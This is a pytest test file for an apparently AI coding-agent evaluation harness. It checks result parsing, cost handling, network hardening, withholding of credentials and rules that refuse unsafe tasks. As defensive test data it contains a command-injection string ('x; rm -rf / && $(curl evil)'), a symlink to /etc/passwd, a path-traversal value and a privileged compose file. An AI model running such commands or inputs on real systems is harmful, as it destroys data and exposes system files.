"""Pure logic: outcome definitions, Harbor result parsing and command building, task acceptance rules."""

import hashlib
import importlib.util
import json
import re
import shutil
import subprocess
import sys
from decimal import Decimal
from pathlib import Path

import pytest

from agenteval.config import REPO_ROOT, get_settings
from agenteval.harbor import HarborRunner, TrialSpec, network_enforcement, parse_result
from agenteval.tasks import TaskError, dir_digest, read_task
from agenteval.worker import _resolve, job_name

DEMO_TASK = REPO_ROOT / "demo/tasks/ledgerly--tax-rounding-half-up"
PRIMARY = "fixes-the-bug"


def _result(tmp_path: Path, **fields: object) -> Path:
    path = tmp_path / "trial" / "result.json"
    path.parent.mkdir()
    path.write_text(json.dumps({"started_at": "2026-12-03T08:32:05.717662Z", **fields}))
    return path


def test_usage_harbor_does_not_report_stays_none_rather_than_zero(tmp_path: Path) -> None:
    usage = {"n_input_tokens": None, "n_cache_tokens": None, "n_output_tokens": None, "cost_usd": None}
    outcome = parse_result(_result(tmp_path, agent_result=usage, verifier_result={"rewards": {PRIMARY: 1.0}}))
    assert outcome.cost_usd is None
    assert outcome.n_input_tokens is None
    assert outcome.rewards == {PRIMARY: 1.0}
    assert outcome.started_at is not None and outcome.started_at.tzinfo is not None


def test_reported_usage_is_kept_exactly(tmp_path: Path) -> None:
    usage = {"n_input_tokens": 1200, "n_cache_tokens": 0, "n_output_tokens": 340, "cost_usd": 0.32}
    outcome = parse_result(_result(tmp_path, agent_result=usage))
    assert outcome.cost_usd == Decimal("0.32")
    assert (outcome.n_input_tokens, outcome.n_cache_tokens, outcome.n_output_tokens) == (1200, 0, 340)


@pytest.mark.parametrize("reported", [1e12, "1e30", 1_000_000, "999999.9999995"])
def test_a_cost_or_a_count_too_large_to_store_stays_unavailable_and_never_costs_the_result(
    tmp_path: Path, reported: object
) -> None:
    """The cost column holds less than a million dollars. A larger number would fail the write that
    records the whole trial, so it is treated as what it is: not a believable measurement."""
    usage = {"cost_usd": reported, "n_input_tokens": 2**63, "n_output_tokens": 2**63 - 1}
    outcome = parse_result(_result(tmp_path, agent_result=usage, verifier_result={"rewards": {PRIMARY: 1.0}}))
    assert outcome.cost_usd is None and outcome.rewards == {PRIMARY: 1.0}
    assert (outcome.n_input_tokens, outcome.n_output_tokens) == (None, 2**63 - 1)
    (tmp_path / "other").mkdir()
    kept = parse_result(_result(tmp_path / "other", agent_result={"cost_usd": "999999.999999"}))
    assert kept.cost_usd == Decimal("999999.999999")


@pytest.mark.parametrize("reported", [-0.5, "-1", -0.0000001, float("-inf")])
def test_a_negative_cost_is_not_a_cost_and_stays_unavailable(tmp_path: Path, reported: object) -> None:
    """A budget that summed a negative number would grow with every such trial."""
    result = tmp_path / "result.json"
    result.write_text(
        json.dumps(
            {"agent_result": {"cost_usd": reported}, "verifier_result": {"rewards": {"a": 1}}}
        ).replace("-Infinity", '"-inf"')
    )
    outcome = parse_result(result)
    assert outcome.cost_usd is None and outcome.rewards == {"a": 1.0}


def test_a_trial_the_verifier_never_graded_has_no_rewards(tmp_path: Path) -> None:
    outcome = parse_result(_result(tmp_path, exception_info={"exception_type": "RuntimeError"}))
    assert outcome.rewards is None
    assert outcome.exception_type == "RuntimeError"


def _spec(**changes: object) -> TrialSpec:
    base = {
        "task_dir": DEMO_TASK, "job_name": "job-t0", "agent": "oracle", "model": None, "agent_kwargs": {},
        "needs_network": False,
    }  # fmt: skip
    return TrialSpec(**{**base, **changes})


def test_every_trial_is_hardened_and_offline_unless_the_agent_needs_its_model() -> None:
    runner = HarborRunner(get_settings())
    offline, online = runner.command(_spec()), runner.command(_spec(needs_network=True))
    assert any(arg.endswith("hardening.compose.yaml") for arg in offline)
    assert any(arg.endswith("hardening.compose.yaml") for arg in online)
    assert any(arg.endswith("no-network.compose.yaml") for arg in offline)
    assert not any(arg.endswith("no-network.compose.yaml") for arg in online)
    assert network_enforcement(_spec()) == "none-overlay"
    assert network_enforcement(_spec(needs_network=True)) == "harbor-policy"


def test_a_hostile_kwarg_stays_one_argument_and_never_reaches_a_shell() -> None:
    hostile = "x; rm -rf / && $(curl evil)"
    command = HarborRunner(get_settings()).command(_spec(agent_kwargs={"report": hostile, "retries": 3}))
    assert f"report={hostile}" in command
    assert "retries=3" in command
    assert all(isinstance(arg, str) for arg in command)


def test_provider_credentials_never_reach_harbor(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("OPENAI_API_KEY", "sk-not-a-real-key")
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-ant-not-a-real-key")
    environment = HarborRunner(get_settings()).environment()
    assert set(environment) == {"PATH", "HOME", "HARBOR_TELEMETRY", "PYTHONPATH"}
    assert environment["HARBOR_TELEMETRY"] == "0"


def test_our_digest_equals_the_one_upstream_checkers_record() -> None:
    spec = importlib.util.spec_from_file_location(
        "relai_common", REPO_ROOT / "third_party/relai/bin/_common.py"
    )
    assert spec and spec.loader
    upstream = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = upstream  # its dataclasses look their module up by name
    spec.loader.exec_module(upstream)
    assert dir_digest(DEMO_TASK) == upstream.dir_digest(DEMO_TASK)


def test_the_digest_follows_task_content_but_not_the_readme(tmp_path: Path) -> None:
    copy = tmp_path / DEMO_TASK.name
    shutil.copytree(DEMO_TASK, copy)
    original = dir_digest(copy)
    (copy / "README.md").write_text("notes for people")
    assert dir_digest(copy) == original
    hidden = copy / "tests/hidden/test_relai_tax_rounding.py"
    hidden.write_text(hidden.read_text() + "\n# weakened\n")
    assert dir_digest(copy) != original


def _task(tmp_path: Path, *, user: str = "coder", task_id: str = "t1", primary: str = PRIMARY) -> Path:
    task = tmp_path / "t1"
    (task / "environment").mkdir(parents=True)
    (task / "task.toml").write_text(
        f'[agent]\nuser = "{user}"\n[metadata.relai]\nid = "{task_id}"\n'
        f'[metadata.relai.coding]\nprimary = "{primary}"\n'
        f'[[metadata.relai.evaluators]]\nid = "{PRIMARY}"\ntype = "code"\n'
    )
    return task


def test_the_demo_task_is_accepted() -> None:
    key, evaluators, primary = read_task(DEMO_TASK)
    assert key == DEMO_TASK.name
    assert primary == PRIMARY
    assert {e["id"] for e in evaluators} == {PRIMARY, "no-regressions", "tests-untouched", "in-scope"}


def test_a_task_whose_agent_runs_as_root_is_refused(tmp_path: Path) -> None:
    with pytest.raises(TaskError, match="non-root"):
        read_task(_task(tmp_path, user="root"))


def test_a_task_that_ships_its_own_compose_file_is_refused(tmp_path: Path) -> None:
    task = _task(tmp_path)
    (task / "environment/docker-compose.yaml").write_text("services: {main: {privileged: true}}\n")
    with pytest.raises(TaskError, match="compose"):
        read_task(task)


def test_a_task_with_a_symlink_is_refused(tmp_path: Path) -> None:
    task = _task(tmp_path)
    (task / "environment/escape").symlink_to("/etc/passwd")
    with pytest.raises(TaskError, match="symlink"):
        read_task(task)


def test_a_task_whose_id_or_primary_check_is_wrong_is_refused(tmp_path: Path) -> None:
    with pytest.raises(TaskError, match="folder name"):
        read_task(_task(tmp_path, task_id="other"))
    shutil.rmtree(tmp_path / "t1")
    with pytest.raises(TaskError, match="primary"):
        read_task(_task(tmp_path, primary="not-declared"))


def test_a_task_kwarg_cannot_point_outside_the_task(tmp_path: Path) -> None:
    task = _task(tmp_path)
    (task / "fix.patch").write_text("diff")
    assert _resolve(task, "task:fix.patch") == str((task / "fix.patch").resolve())
    assert _resolve(task, "plain value") == "plain value"
    with pytest.raises(ValueError, match="inside the task"):
        _resolve(task, "task:../../etc/passwd")
    with pytest.raises(ValueError, match="inside the task"):
        _resolve(task, "task:missing.patch")


def test_each_try_gets_its_own_harbor_job_name() -> None:
    attempt = "3f0c9a1e-0000-0000-0000-000000000000"
    assert job_name(attempt, 0) != job_name(attempt, 1)  # type: ignore[arg-type]


def test_a_symlink_to_a_directory_is_refused_too(tmp_path: Path) -> None:
    task = _task(tmp_path)
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "secret.txt").write_text("host data")
    (task / "environment/linked").symlink_to(outside, target_is_directory=True)
    with pytest.raises(TaskError, match="symlink"):
        read_task(task)


@pytest.mark.parametrize("user", ["0:0", "root:root", "00", " root ", "0:wheel"])
def test_root_is_refused_however_it_is_spelled(tmp_path: Path, user: str) -> None:
    with pytest.raises(TaskError, match="non-root"):
        read_task(_task(tmp_path, user=user))


def test_an_evaluator_without_an_id_is_a_task_error_not_a_crash(tmp_path: Path) -> None:
    task = _task(tmp_path)
    toml = task / "task.toml"
    toml.write_text(toml.read_text() + '[[metadata.relai.evaluators]]\ntype = "code"\n')
    with pytest.raises(TaskError, match="evaluator"):
        read_task(task)


@pytest.mark.parametrize(
    "content",
    [
        "not json at all",
        "[]",
        '{"verifier_result": "oops"}',
        '{"verifier_result": {"rewards": ["a", "b"]}}',
        '{"verifier_result": {"rewards": {}}}',
        '{"exception_info": "boom", "agent_result": {"cost_usd": "abc", "n_input_tokens": "many"}}',
        '{"started_at": "yesterday"}',
    ],
)
def test_a_malformed_result_file_means_no_verdict_and_never_a_crash(tmp_path: Path, content: str) -> None:
    path = tmp_path / "trial" / "result.json"
    path.parent.mkdir()
    path.write_text(content)
    outcome = parse_result(path)
    assert outcome.rewards is None
    assert outcome.cost_usd is None and outcome.n_input_tokens is None
    assert outcome.trial_dir == path.parent


def test_non_numeric_scores_are_dropped_rather_than_trusted(tmp_path: Path) -> None:
    outcome = parse_result(
        _result(tmp_path, verifier_result={"rewards": {PRIMARY: 1, "in-scope": "yes", "x": True}})
    )
    assert outcome.rewards == {PRIMARY: 1.0}


def test_cleanup_never_raises_when_docker_hangs_or_is_missing(monkeypatch: pytest.MonkeyPatch) -> None:
    runner = HarborRunner(get_settings())
    trial = get_settings().jobs_dir / "cleanup-job" / "trial-x"
    trial.mkdir(parents=True, exist_ok=True)
    for failure in (FileNotFoundError("docker"), subprocess.TimeoutExpired("docker", 60)):

        def broken(*args: object, _failure: Exception = failure, **kwargs: object) -> None:
            raise _failure

        monkeypatch.setattr(subprocess, "run", broken)
        runner.remove_leftovers("cleanup-job")


def test_an_orphaned_harbor_process_is_found_by_its_job_name_without_a_pid() -> None:
    name = "orphan-test-job-t0"
    orphan = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)", "--job-name", name])
    try:
        runner = HarborRunner(get_settings())
        assert orphan.pid in runner.pids_for(name)
        runner.stop(name)
        assert orphan.wait(timeout=10) != 0
        assert runner.pids_for(name) == []
    finally:
        if orphan.poll() is None:
            orphan.kill()


def test_vendored_upstream_files_are_byte_identical_to_what_provenance_records() -> None:
    vendored = REPO_ROOT / "third_party/relai"
    recorded = re.findall(
        r"^\| `([^`]+)` \| `[^`]+` \| `([0-9a-f]{64})` \|$",
        (vendored / "PROVENANCE.md").read_text(),
        re.MULTILINE,
    )
    assert len(recorded) == 10
    for relative, expected in recorded:
        assert hashlib.sha256((vendored / relative).read_bytes()).hexdigest() == expected, relative
    task_tests = DEMO_TASK / "tests"
    for name in ("coding_checks.py", "test.sh"):
        assert (task_tests / name).read_bytes() == (vendored / "verifier" / name).read_bytes(), name
